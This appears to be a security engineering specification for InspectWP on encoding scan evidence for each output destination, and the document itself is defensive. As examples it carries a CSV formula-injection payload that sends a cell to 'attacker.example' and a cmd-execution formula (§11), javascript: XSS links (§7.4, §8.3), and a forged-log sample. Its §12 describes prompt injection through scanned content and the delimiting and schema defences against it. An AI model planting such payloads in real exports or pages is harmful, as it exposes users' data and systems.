# InspectWP - Output Encoding

**Project:** InspectWP  
**Document:** Output Encoding  
**Version:** 1.0  
**Status:** Approved  
**Owner:** Security Engineering Team  
**Last Updated:** 31 July 2026

---

# 1. Purpose

`INPUT_VALIDATION.md` §8.4 states the rule this document implements: **validate on input, encode on output, and never confuse the two.**

The reason the two must stay separate is specific to InspectWP. Finding evidence is an *observation* about a website, and the stored value must be the observed value. HTML-escaping a server banner at capture would mean a JSON API response shows `&lt;script&gt;` where the scanner actually saw `<script>` — which misrepresents the finding and makes the evidence untrustworthy for the very audience that needs it.

So the raw observation is stored once, and every consumer encodes for its own context. This document specifies the encoding for each of the eight destinations, and what happens when one is missed.

Threat: **T2** — injection of scanned-site content — primarily, with **T6** and **T9** contributing.

---

# 2. Scope

## In Scope

- The encode-per-destination principle
- JSON response encoding
- HTML escaping in reports
- PDF text rendering
- Application UI rendering
- Markdown rendering
- Log field encoding
- Filename and header encoding
- AI prompt delimiting
- CSV and export encoding

## Out of Scope

| Concern | Authoritative Document |
|---------|------------------------|
| Input validation | `INPUT_VALIDATION.md` |
| The XSS threat model | `XSS.md` |
| CSP | `HEADERS.md` §5 |
| Report escaping implementation | `../07_REPORTS/HTML_REPORT.md` §10 |
| Prompt construction | `../06_AI/PROMPTS.md` |

---

# 3. Threat Model

| # | Attack | Destination | Section |
|---|--------|-------------|---------|
| G1 | Script executes in a rendered report | Report HTML | §6 |
| G2 | Script executes in the application | Application UI | §7 |
| G3 | Script executes via markdown | Knowledge base, AI output | §8 |
| G4 | Forged or misleading log entries | Logs | §9 |
| G5 | Header injection via a filename | Download headers | §10 |
| G6 | Formula execution in a spreadsheet | CSV export | §11 |
| G7 | Prompt instruction confusion | AI prompt | §12 |
| G8 | JSON structure break | API response | §5 |
| G9 | Content-type confusion causing HTML rendering | Any response | §4.4 |

---

# 4. The Principle

## 4.1 One Value, Eight Destinations

```
                    finding_instances.evidence
              (stored exactly as the scanner observed it)
                              │
    ┌────────────┬────────────┼────────────┬────────────┐
    ▼            ▼            ▼            ▼            ▼
JSON API    Report HTML    PDF text    App UI      Log field
JSON escape  HTML entity   no markup   React       structured
             + sanitize    interp.     escaping    field
    │            │            │            │            │
    ▼            ▼            ▼            ▼            ▼
    └────────────┴────────────┼────────────┴────────────┘
                              │
              ┌───────────────┼───────────────┐
              ▼               ▼               ▼
         Filename        CSV cell        AI prompt
         allowlist       formula         delimited +
         + RFC 5987      neutralize      labelled
```

## 4.2 Why Encoding Cannot Happen Once, at Capture

| If we encoded at capture as… | Then |
|------------------------------|------|
| HTML | JSON responses show entities; the API is wrong |
| JSON | HTML reports show backslash escapes |
| Plain text | Evidence loses the structure that makes it evidence |

There is no single encoding correct for all eight destinations, because each has a different set of characters that carry meaning. Encoding at capture forces a choice that is wrong for seven consumers.

## 4.3 The Corollary: Every New Consumer Must Encode

Adding a destination means adding an encoding decision. `../01_ARCHITECTURE/DECISIONS.md` `ADR-019` makes output encoding an explicit security-review item for exactly this reason — a new consumer that forgets is an injection vulnerability introduced by a feature that looked unrelated to security.

`VERIFICATION.md` §13 asserts the corpus against every destination, so a new one without encoding fails a test rather than shipping.

## 4.4 `nosniff` Is a Prerequisite Everywhere — G9

`HEADERS.md` §6 sets `X-Content-Type-Options: nosniff` on every response on every surface.

Without it, correct encoding can still be defeated: a browser that infers HTML from content renders a JSON response as a document, and the JSON escaping that made the response safe as JSON does not make it safe as HTML.

Encoding is correct for a declared type. `nosniff` is what makes the declared type authoritative.

---

# 5. JSON Responses — G8

## 5.1 The Serializer Handles It

Pydantic and the JSON encoder escape `"`, `\`, and control characters. String concatenation is never used to build a response body.

## 5.2 What JSON Escaping Does and Does Not Do

| Provides | Does Not Provide |
|----------|------------------|
| Structural integrity of the document | Safety when the value is later rendered as HTML |
| Correct round-tripping of any byte sequence | Safety when the value is written to a log |
| Unambiguous parsing | Safety when the value becomes a filename |

A `<script>` tag in a JSON string is perfectly valid JSON and perfectly safe *as JSON*. It becomes dangerous only when a consumer renders it, which is why §7 and §6 exist.

**This is the most common misunderstanding in this area**: "the API escapes it" is not a defence for a client that renders it.

## 5.3 Non-ASCII Is Not Escaped

Responses are UTF-8 with literal non-ASCII characters rather than `\uXXXX` sequences.

Escaping would be safe and is unnecessary given a correct `Content-Type` with charset, and it inflates response size substantially for non-Latin content — which matters for the evidence-heavy findings responses in `../04_API/findings.md`.

## 5.4 `null` Is Never Rendered as Zero

Not an injection concern, and it belongs in this document because it is an encoding correctness rule enforced across all four consumer folders.

`../05_FRONTEND/COMPONENT_GUIDELINES.md` §8.3 and `../07_REPORTS/REPORT_ENGINE.md` §9 both require `null` to render as an explicit absence indicator. A security score of `null` — meaning "not yet computed" — displayed as `0` tells a customer their site scored zero, which is `../00_OVERVIEW/00_PROJECT_VISION.md` §4's "never exaggerate" violated by a formatting default.

---

# 6. Report HTML — G1

The highest-consequence destination. `../07_REPORTS/HTML_REPORT.md` §10 is authoritative; the security reasoning:

## 6.1 Three Layers

| Layer | Control | Holds If |
|-------|---------|----------|
| 1 | Template autoescaping | The other two fail |
| 2 | Explicit sanitization of any structured content | Autoescaping is bypassed |
| 3 | CSP in a `<meta>` tag | Both fail |

## 6.2 Autoescaping Is Never Disabled

The template engine escapes by default. There is no `|safe`, no `|raw`, no `markupsafe.Markup()` wrapper applied to any value derived from scan data.

**The rule is absolute for scanned content.** A template author who needs to emit markup must emit it as a literal in the template, never by marking a data value trusted. `VERIFICATION.md` §13.2 greps the templates for escape-disabling constructs, because this is a single-character mistake with a total consequence.

## 6.3 The Five Characters and Why All Five

`&`, `<`, `>`, `"`, `'` — escaped in every context.

Escaping only `<` and `>` is a common shortcut and it fails inside an attribute: a value placed in `title="{{ value }}"` containing a quote escapes the attribute and can add an event handler without any angle bracket. `'` matters for single-quoted attributes, and `&` must be escaped first or double-encoding produces visible artifacts.

## 6.4 Attribute Values Are Quoted Always

An unquoted attribute value terminates at whitespace, so a value containing a space can introduce a new attribute even fully entity-escaped.

Every attribute in every report template is quoted. This is a template convention rather than a runtime check, so it is verified by template review and by the injection corpus.

## 6.5 Scanned Content Never Reaches a Dangerous Context

| Context | Permitted for Scanned Content |
|---------|:-----------------------------:|
| Element text | Yes, escaped |
| Quoted attribute value | Yes, escaped |
| `href` or `src` | **No** |
| Inside `<script>` | **No** |
| Inside `<style>` | **No** |
| An event handler attribute | **No** |
| A CSS property value | **No** |

The last five are contexts where entity escaping is **not sufficient** — a URL context needs URL encoding plus scheme validation, a script context needs JavaScript string encoding, and a CSS context has its own escaping rules with edge cases.

Rather than implementing three additional encoders correctly, the report content model forbids scanned content from reaching those contexts at all. `../07_REPORTS/REPORT_ENGINE.md` §6's discriminated-union section model is what makes that enforceable: a section type determines its rendering context, and no section type places evidence in a URL or a script.

## 6.6 The CSP Is the Backstop

```
default-src 'none'; style-src 'unsafe-inline'; script-src 'unsafe-inline';
img-src data:; font-src 'none'; connect-src 'none'; form-action 'none'; base-uri 'none'
```

`connect-src 'none'` and `img-src data:` mean an injected script has no way to send data anywhere. `HEADERS.md` §3.2 explains why this artifact policy is stricter than the application's.

---

# 7. Application UI — G2

## 7.1 React Escapes by Default

`{value}` in JSX is escaped. This covers the overwhelming majority of rendering.

## 7.2 `dangerouslySetInnerHTML` Is Prohibited for Scan Data

`../05_FRONTEND/COMPONENT_GUIDELINES.md` §9 forbids it entirely for any value derived from findings, evidence, scans, or AI output.

It is permitted only for content authored inside the repository — for instance a static marketing block — and every use requires a security review per `ADR-019`.

## 7.3 The Application Never Renders the Report Artifact

`../05_FRONTEND/REPORT_PAGE.md` §6.2 is the decisive control: the report view is rendered from API data through normal React components, not by embedding the generated HTML.

If the artifact were rendered in an iframe or injected into the DOM, scanned-site content would execute in the application's origin — with access to the DOM, and to whatever the application holds. `HEADERS.md` §5.7 sets `frame-src 'none'` so a future attempt to embed it is blocked rather than working.

## 7.4 URL Contexts in the UI

A value that becomes an `href` is scheme-validated before rendering. `javascript:` and `data:` are rejected.

React does **not** protect against this — `<a href={value}>` with `value = "javascript:alert(1)"` produces a working XSS. React escapes text; it does not validate URLs. `../05_FRONTEND/COMPONENT_GUIDELINES.md` §9.4 requires a link component that validates the scheme, and no raw `href` from data.

Scan data does not currently produce user-facing links, but knowledge base references do — `../02_SCANNER/SECURITY_KNOWLEDGE_BASE.md` §10 restricts those to authoritative sources, which is an authoring control, and scheme validation is the rendering control.

---

# 8. Markdown — G3

## 8.1 Where Markdown Appears

| Source | Trust |
|--------|-------|
| Knowledge base entries | Authored by administrators — trusted but reviewed |
| AI-generated narrative | Untrusted; model output |
| Scanned content | **Never rendered as markdown** |

## 8.2 Markdown Is Rendered With HTML Disabled

Most markdown renderers pass raw HTML through by default, which makes markdown rendering an HTML injection path.

`../05_FRONTEND/COMPONENT_GUIDELINES.md` §9.5 and `../07_REPORTS/REPORT_ENGINE.md` §8 both configure the renderer with inline and block HTML disabled. Markdown syntax renders; embedded HTML is escaped and displayed as text.

## 8.3 Markdown Link Syntax Still Needs Scheme Validation

`[click](javascript:alert(1))` is valid markdown and produces a working `javascript:` link in a renderer that does not check.

The renderer is configured with a scheme allowlist of `http`, `https`, and `mailto`. This is separate from disabling HTML — a renderer with HTML off and no scheme check is still exploitable.

## 8.4 AI Output Is Sanitized Even Though It Is Ours

Model output is untrusted. `../06_AI/HALLUCINATION_PREVENTION.md` covers grounding; this is the injection concern.

A prompt injection from scanned content — **T2** — could cause a model to emit markdown containing a link or HTML. The four validation gates in `../06_AI/AI_ARCHITECTURE.md` §12 include a safety gate, and rendering with HTML disabled and schemes allowlisted is the layer that holds if the gate misses something.

---

# 9. Logs — G4

## 9.1 Structured Fields, Never Interpolation

```python
# Correct
logger.info("scan.rule_failed", rule_id=rule.id, error_class=type(exc).__name__)

# Wrong
logger.info(f"scan rule {rule.id} failed: {exc}")
```

The interpolated form permits a value containing newlines to create additional log lines, which can forge entries — `INJECTED: admin login succeeded` appearing as a genuine record.

Structured logging emits fields as JSON values, where a newline is escaped and cannot break out of the field.

## 9.2 What Is Never Logged

`AUDIT_LOGGING.md` §6.2 holds the full list. The categories: credentials, tokens, hashes, secrets, evidence content, prompt bodies, and full request or response bodies.

## 9.3 Scanned Content in Logs Is Bounded and Fielded

Where a log line must reference scanned content — a rule failure that includes the offending header name — it appears as a structured field, truncated to 256 characters.

The value is never used as the log message itself, because a message is the field most likely to be displayed unescaped in a log viewer.

## 9.4 Log Viewers Are a Rendering Destination

Easy to forget. A log aggregator's web interface renders log fields, and a field containing markup is an XSS vector in the operations tooling.

InspectWP does not control the third-party viewer, so the control is at emission: structured fields, bounded length, and no HTML-bearing content in a message string. `HEADERS.md` §8.2 makes the same point about the CSP report viewer — an XSS in a security monitoring tool is entirely plausible and particularly unfortunate.

---

# 10. Filenames and Headers — G5

## 10.1 The Threat

A report filename is derived from the website domain and the scan date. The domain is user-supplied, and a filename reaches a `Content-Disposition` header.

```
Content-Disposition: attachment; filename="inspectwp-example.com-2026-07-31.pdf"
```

A domain containing `"` breaks the quoted string. A domain containing CR/LF injects a header. A domain containing `../` may traverse if the name ever touches a filesystem.

## 10.2 The Construction

`../07_REPORTS/EXPORTS.md` §5.5:

| Step | Rule |
|------|------|
| 1 | Character allowlist: `A–Z a–z 0–9 . - _` |
| 2 | Everything else replaced with `-` |
| 3 | Collapse consecutive separators |
| 4 | Strip leading and trailing separators and dots |
| 5 | Truncate to 100 characters |
| 6 | Fall back to a generated name if the result is empty |
| 7 | Emit both `filename=` and `filename*=UTF-8''…` |

**An allowlist rather than a denylist.** A denylist of `"`, CR, LF, and `/` misses backslash on Windows, semicolon in header parsing, and whatever the next parsing quirk is. An allowlist of the characters that are known safe cannot miss anything.

## 10.3 Both Header Forms

`filename=` carries the sanitized ASCII form for broad compatibility. `filename*=UTF-8''` carries the percent-encoded UTF-8 form per RFC 5987, so an internationalized domain produces a readable name in browsers that support it.

Emitting only the second breaks older clients; only the first mangles non-ASCII domains.

## 10.4 Storage Keys Are Not Filenames

`../07_REPORTS/STORAGE.md` §4.3 makes storage keys opaque and derived from identifiers rather than from user input.

So the user-influenced filename appears only in a response header, never as a path. That removes path traversal from the threat model entirely rather than defending against it.

---

# 11. CSV and Spreadsheet Exports — G6

## 11.1 Formula Injection

A CSV cell beginning with `=`, `+`, `-`, `@`, tab, or carriage return is interpreted as a formula by Excel, LibreOffice, and Google Sheets.

`=HYPERLINK("https://attacker.example?d="&A1,"Click")` in an exported findings CSV exfiltrates the neighbouring cell when a user opens the file and permits the prompt. `=cmd|' /c calc'!A1` has been used for command execution in older Excel versions.

## 11.2 The Neutralization

A cell whose first character is one of the dangerous set is prefixed with a single quote, and the cell is quoted.

```
Raw:        =HYPERLINK("https://attacker.example","x")
Emitted:    "'=HYPERLINK(""https://attacker.example"",""x"")"
```

The leading apostrophe forces text interpretation. Internal quotes are doubled per RFC 4180.

## 11.3 Why This Matters Here Specifically

Findings contain scanned-site content — header values, banners, extracted text. An attacker who controls a website InspectWP scans controls the content of a CSV a customer will open in a spreadsheet application.

`../07_REPORTS/EXPORTS.md` §7 specifies the CSV export. This is stored injection with a delivery path through a trusted export, which is exactly the **T2** shape.

## 11.4 The Trade

Neutralization makes a cell that legitimately begins with `-` — a negative number, a value like `-none-` — display with a leading apostrophe in some applications.

Accepted. A visible apostrophe is a cosmetic flaw; a formula that runs is a compromise. `../07_REPORTS/EXPORTS.md` §7.3 notes the JSON export as the format for machine consumption, where no neutralization is needed.

---

# 12. AI Prompts — G7

## 12.1 Prompt Construction Is an Encoding Problem

A prompt is a single text field, and instructions and data occupy the same channel. That is the structural reason prompt injection exists — unlike SQL, there is no parameterization that separates them.

## 12.2 The Layers

`../06_AI/PROMPTS.md` §7:

| Layer | Control |
|-------|---------|
| 1 | Untrusted content in explicitly delimited blocks |
| 2 | Labelled as untrusted data, with an instruction not to follow it |
| 3 | Length-bounded so it cannot dominate the context |
| 4 | Output validated against a schema and grounded against source data |

## 12.3 Delimiter Collision Is Handled

Content containing the delimiter sequence would break out of its block. Occurrences of the delimiter within untrusted content are neutralized before assembly.

The same problem as quote escaping in every other context, in a channel where the "syntax" is a convention rather than a grammar — which is why the fourth layer matters most.

## 12.4 Layer 4 Is Where the Real Defence Is

Layers 1–3 are best-effort. There is no delimiting scheme a sufficiently clever injection cannot address, because the model is interpreting natural language rather than parsing a format.

The defence that holds is **structural**: `../06_AI/AI_ARCHITECTURE.md` §13 makes findings, severities, and scores absent from every AI output schema, so a fully successful injection produces misleading prose and cannot falsify a security finding. `../06_AI/HALLUCINATION_PREVENTION.md` then discards output not grounded in the source data.

This is the encoding destination where encoding is *least* effective, and where the containment is strongest — worth stating plainly rather than implying the delimiters solve it.

---

# 13. Encoding Matrix

| Destination | Encoding | Backstop | Owner |
|-------------|----------|----------|-------|
| JSON API | JSON string escaping | `nosniff`, `default-src 'none'` | Serializer |
| Report HTML | HTML entities, 5 chars | Sanitization + CSP | `../07_REPORTS/HTML_REPORT.md` |
| Report PDF | Text-only, no markup interpretation | Chromium without network | `../07_REPORTS/PDF_REPORT.md` |
| Report JSON | JSON escaping | Consumer's responsibility | `../07_REPORTS/JSON_REPORT.md` |
| Application UI | React escaping | CSP nonce | `../05_FRONTEND/COMPONENT_GUIDELINES.md` |
| Markdown | HTML disabled, scheme allowlist | CSP | Both renderers |
| Logs | Structured fields, truncated | Redaction before construction | `AUDIT_LOGGING.md` |
| Filenames | Character allowlist, dual header | Opaque storage keys | `../07_REPORTS/EXPORTS.md` |
| CSV | Formula neutralization, RFC 4180 quoting | — | `../07_REPORTS/EXPORTS.md` |
| AI prompt | Delimiting, labelling, bounding | Schema exclusion + grounding | `../06_AI/PROMPTS.md` |

## 13.1 Every Row Has a Backstop Except CSV

CSV has no second layer, because there is no equivalent of a CSP for a spreadsheet application — the file is interpreted entirely by software InspectWP does not control.

That makes the neutralization in §11.2 the single control, which is why `../07_REPORTS/EXPORTS.md` §7.3 recommends JSON for programmatic consumption and why the CSV path is tested against the full corpus rather than sampled.

---

# 14. Rules

| Rule | Threat |
|------|--------|
| Values are stored raw and encoded per destination | All |
| Encoding never happens at capture | Correctness |
| A new consumer of scan data requires an encoding decision under `ADR-019` | All |
| `nosniff` is set on every response on every surface | G9 |
| JSON responses are serializer-built, never concatenated | G8 |
| "The API escapes it" is never a defence for a rendering client | G1, G2 |
| `null` is never rendered as `0` | Trust |
| Template autoescaping is never disabled for scan data | G1 |
| All five HTML metacharacters are escaped in every context | G1 |
| All attributes in report templates are quoted | G1 |
| Scanned content never enters a URL, script, style, or event-handler context | G1 |
| `dangerouslySetInnerHTML` is prohibited for scan-derived data | G2 |
| The application never renders the report artifact | G2 |
| `href` values from data are scheme-validated; React does not do this | G2 |
| Markdown renders with HTML disabled and a scheme allowlist | G3 |
| AI markdown output is sanitized despite originating from us | G3 |
| Logs use structured fields; never f-string interpolation of values | G4 |
| Scanned content in logs is a bounded field, never the message | G4 |
| Filenames use a character allowlist, not a denylist | G5 |
| Both `filename=` and `filename*=` are emitted | G5 |
| Storage keys are opaque and never derived from user input | G5 |
| CSV cells beginning with a formula character are neutralized | G6 |
| Untrusted prompt content is delimited, labelled, and bounded | G7 |
| AI output schemas exclude findings, severity, and scores | G7 |

---

# 15. Verification

The injection corpus is one shared list — script tags, event handlers, `javascript:` URLs, entity-encoded variants, CRLF sequences, formula prefixes, delimiter sequences, null bytes, and RTL override characters — asserted against every destination.

| Assertion | Type |
|-----------|------|
| Evidence containing a script tag survives storage byte-identically | Automated |
| The same value appears escaped in a JSON response | Automated |
| The same value appears entity-escaped in report HTML | Automated |
| The same value renders as text in a generated PDF | Automated |
| The same value renders as text in the application, verified in a browser | Automated, Playwright |
| No script executes when a report containing the corpus is opened | Automated, Playwright |
| No report template contains an escape-disabling construct | Automated, grep |
| No component passes scan-derived data to `dangerouslySetInnerHTML` | Automated, lint rule |
| The application does not embed the report artifact in any frame | Automated |
| A `javascript:` URL in a knowledge base reference does not produce a working link | Automated |
| Markdown containing raw HTML renders as text | Automated |
| Markdown containing a `javascript:` link renders inert | Automated |
| A value containing CRLF produces one log line, not two | Automated |
| A filename derived from a domain containing `"` and CRLF is safe in the header | Automated |
| A filename derived from a hostile domain contains only allowlisted characters | Automated |
| Both `Content-Disposition` filename forms are present | Automated |
| A CSV cell beginning with `=` is emitted with a leading apostrophe | Automated |
| Every formula-prefix character is neutralized | Automated |
| Untrusted prompt content containing the delimiter does not break the block | Automated |
| No AI output schema contains a severity, score, or finding field | Automated, introspection |

## 15.1 One Corpus, Every Destination

The same values go everywhere. A bypass discovered for any destination is added once, and every other destination is immediately tested against it.

`INPUT_VALIDATION.md` §12.1 applies the identical discipline to the malicious-URL corpus, and for the same reason: per-destination corpora are how one path acquires a gap the others do not have.

---

# 16. Summary

Everything in this document follows from one decision: scan data is stored exactly as observed, and each consumer encodes for its own context. The alternative — encoding once at capture — is not merely inconvenient but wrong, because there is no single encoding correct for eight destinations, and because HTML-escaping a server banner at capture would make a JSON API response misreport what the scanner actually found. Evidence that has been silently altered is evidence a security professional cannot rely on.

The consequence is that "the API escapes it" is never a defence. JSON escaping guarantees a parseable document and nothing more; a script tag inside a JSON string is valid JSON, perfectly safe as JSON, and dangerous the moment a client renders it. Every rendering consumer owns its own encoding, and `nosniff` is what makes the declared content type authoritative enough for that encoding to mean anything.

Two destinations are handled by refusal rather than by encoding, and both are the stronger choice. Scanned content is forbidden from reaching URL, script, style, and event-handler contexts in reports — because entity escaping is insufficient in all four, and implementing three additional context-specific encoders correctly is a worse bet than a content model that makes those contexts unreachable. And the application never renders the report artifact at all, rendering the report view from API data instead, so scanned-site content never executes in our origin; `frame-src 'none'` means a future attempt to embed it is blocked rather than quietly working.

Two destinations deserve more attention than they usually get. CSV formula injection is a real delivery path here specifically because findings contain content controlled by whoever owns the scanned website — so an attacker can place a formula in a file a customer will open in Excel. And it is the one destination in the matrix with **no backstop**, since no CSP equivalent exists for a spreadsheet application, which makes the neutralization the single control and justifies the cosmetic cost of a visible leading apostrophe on legitimate negative numbers.

The AI prompt is the destination where encoding is weakest and containment is strongest, and saying so is more useful than implying delimiters solve it. Instructions and data share one channel, so no delimiting scheme is proof against a sufficiently clever injection. What actually holds is structural: findings, severities, and scores are absent from every AI output schema, so a fully successful prompt injection produces misleading prose and cannot falsify a security finding.

---

# 17. Related Documents

- `README.md`
- `SECURITY_ARCHITECTURE.md`
- `INPUT_VALIDATION.md`
- `XSS.md`
- `HEADERS.md`
- `API_SECURITY.md`
- `AUDIT_LOGGING.md`
- `VERIFICATION.md`
- `../00_OVERVIEW/00_PROJECT_VISION.md`
- `../01_ARCHITECTURE/DECISIONS.md`
- `../02_SCANNER/SECURITY_KNOWLEDGE_BASE.md`
- `../04_API/findings.md`
- `../05_FRONTEND/COMPONENT_GUIDELINES.md`
- `../05_FRONTEND/REPORT_PAGE.md`
- `../06_AI/PROMPTS.md`
- `../06_AI/AI_ARCHITECTURE.md`
- `../06_AI/HALLUCINATION_PREVENTION.md`
- `../07_REPORTS/REPORT_ENGINE.md`
- `../07_REPORTS/HTML_REPORT.md`
- `../07_REPORTS/PDF_REPORT.md`
- `../07_REPORTS/JSON_REPORT.md`
- `../07_REPORTS/STORAGE.md`
- `../07_REPORTS/EXPORTS.md`

---

# 18. Version History

| Version | Date | Description |
|---------|------|-------------|
| 1.0 | 31 July 2026 | Initial Output Encoding specification |
